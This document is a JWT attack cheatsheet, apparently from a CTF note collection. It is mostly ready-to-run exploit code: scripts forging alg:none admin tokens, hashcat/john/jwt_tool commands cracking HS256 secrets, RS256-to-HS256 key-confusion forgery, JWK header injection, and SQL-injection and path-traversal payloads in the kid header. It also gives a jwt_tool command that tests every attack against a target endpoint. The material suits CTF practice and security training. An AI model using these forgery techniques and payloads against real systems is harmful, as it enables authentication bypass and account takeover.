# 🔑 JWT Attack Cheatsheet

> Back to [[Web-Master]] | [[../00-INDEX/CTF-MASTER-INDEX|Master Index]]

---

## JWT Structure

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiZ3Vlc3QifQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
         ^-- Header (base64url)           ^-- Payload (base64url)       ^-- Signature

Header:  {"alg":"HS256","typ":"JWT"}
Payload: {"user":"guest"}
Signature: HMACSHA256(base64url(header) + "." + base64url(payload), secret)
```

---

## Quick Decode

```bash
# Manual
echo "eyJ1c2VyIjoiZ3Vlc3QifQ" | base64 -d 2>/dev/null || \
  python3 -c "import base64; d='eyJ1c2VyIjoiZ3Vlc3QifQ'; print(base64.b64decode(d + '=' * (4-len(d)%4)).decode())"

# Python
import base64, json
def decode_jwt(token):
    parts = token.split('.')
    for part in parts[:2]:
        padded = part + '=' * (4 - len(part) % 4)
        print(json.loads(base64.urlsafe_b64decode(padded)))

# Online: https://jwt.io
```

---

## Attack 1: Algorithm None

```python
import base64, json, hmac

def b64url_encode(data):
    if isinstance(data, dict):
        data = json.dumps(data, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

# Forge admin token with alg:none
header = {"alg": "none", "typ": "JWT"}
payload = {"user": "admin", "role": "administrator", "iat": 9999999999}

token = f"{b64url_encode(header)}.{b64url_encode(payload)}."
print(f"Forged token: {token}")

# Try variations of "none"
for alg in ["none", "None", "NONE", "nOnE"]:
    header["alg"] = alg
    token = f"{b64url_encode(header)}.{b64url_encode(payload)}."
    print(f"Try: {token}")
```

---

## Attack 2: Crack HS256 Secret

```bash
# hashcat — fastest
hashcat -a 0 -m 16500 TOKEN /usr/share/wordlists/rockyou.txt

# john
echo "TOKEN" > jwt.txt
john --wordlist=/usr/share/wordlists/rockyou.txt jwt.txt --format=HMAC-SHA256

# jwt_tool
pip install jwt_tool
python3 jwt_tool.py TOKEN -C -d /usr/share/wordlists/rockyou.txt

# If secret found, forge new token
import jwt
payload = {"user": "admin", "role": "admin"}
forged = jwt.encode(payload, "found_secret", algorithm="HS256")
print(forged)
```

---

## Attack 3: RS256 → HS256 Key Confusion

```python
# If server uses RS256 (asymmetric) but also accepts HS256:
# Sign with PUBLIC KEY as the HMAC secret
# → Server verifies with public key as HMAC key = success

import jwt, base64

# Get the public key from /jwks.json or /.well-known/jwks.json
public_key = open('public.pem', 'rb').read()

payload = {"user": "admin", "role": "admin"}
forged = jwt.encode(payload, public_key, algorithm="HS256")
print(forged)

# jwt_tool automated
python3 jwt_tool.py TOKEN -X k -pk public.pem
```

---

## Attack 4: JWK Header Injection

```
# Some servers accept a jwk (JSON Web Key) in the JWT header itself
# → Provide your own public key, sign with matching private key

# jwt_tool
python3 jwt_tool.py TOKEN -X i
# Generates a new key pair, embeds public key in header, signs with private key
```

---

## Attack 5: Kid (Key ID) Injection

```python
# The 'kid' parameter specifies which key to use
# Inject SQL or path traversal into kid

# SQL injection in kid
header = {
    "alg": "HS256",
    "typ": "JWT",
    "kid": "' UNION SELECT 'mysecret'-- -"
}
# If DB returns 'mysecret', sign with 'mysecret' as HMAC key

# Path traversal in kid — point to /dev/null (empty key)
header = {
    "alg": "HS256",
    "typ": "JWT",
    "kid": "../../../../dev/null"
}
# Sign with empty string "" as key
import jwt
forged = jwt.encode(payload, "", algorithm="HS256", headers={"kid": "../../../../dev/null"})
```

---

## jwt_tool Full Reference

```bash
pip install jwt_tool
# https://github.com/ticarpi/jwt_tool

# Decode and check
python3 jwt_tool.py TOKEN

# Crack secret
python3 jwt_tool.py TOKEN -C -d wordlist.txt

# Exploit none algorithm
python3 jwt_tool.py TOKEN -X a

# RS256 → HS256 confusion
python3 jwt_tool.py TOKEN -X k -pk public.pem

# Inject JWK header
python3 jwt_tool.py TOKEN -X i

# Test all attacks
python3 jwt_tool.py TOKEN -t http://TARGET/api/endpoint -rh "Authorization: Bearer TOKEN" -M pb

# Tamper payload and resign
python3 jwt_tool.py TOKEN -T
# (interactive — lets you change values)
```

---

## Find JWT in the Wild

```bash
# In HTTP headers
Authorization: Bearer eyJ...
Cookie: session=eyJ...
Cookie: jwt=eyJ...
Cookie: token=eyJ...

# In localStorage (check DevTools → Application → Local Storage)
# In sessionStorage
# In page source / JavaScript files

# Curl with JWT
curl -H "Authorization: Bearer TOKEN" http://TARGET/api/me
```

---

## 🔗 Back to...

- [[Web-Master]] — Web category overview
- [[SSTI-Cheatsheet]] — Template injection
- [[../03-Crypto/Crypto-Master]] — Crypto fundamentals
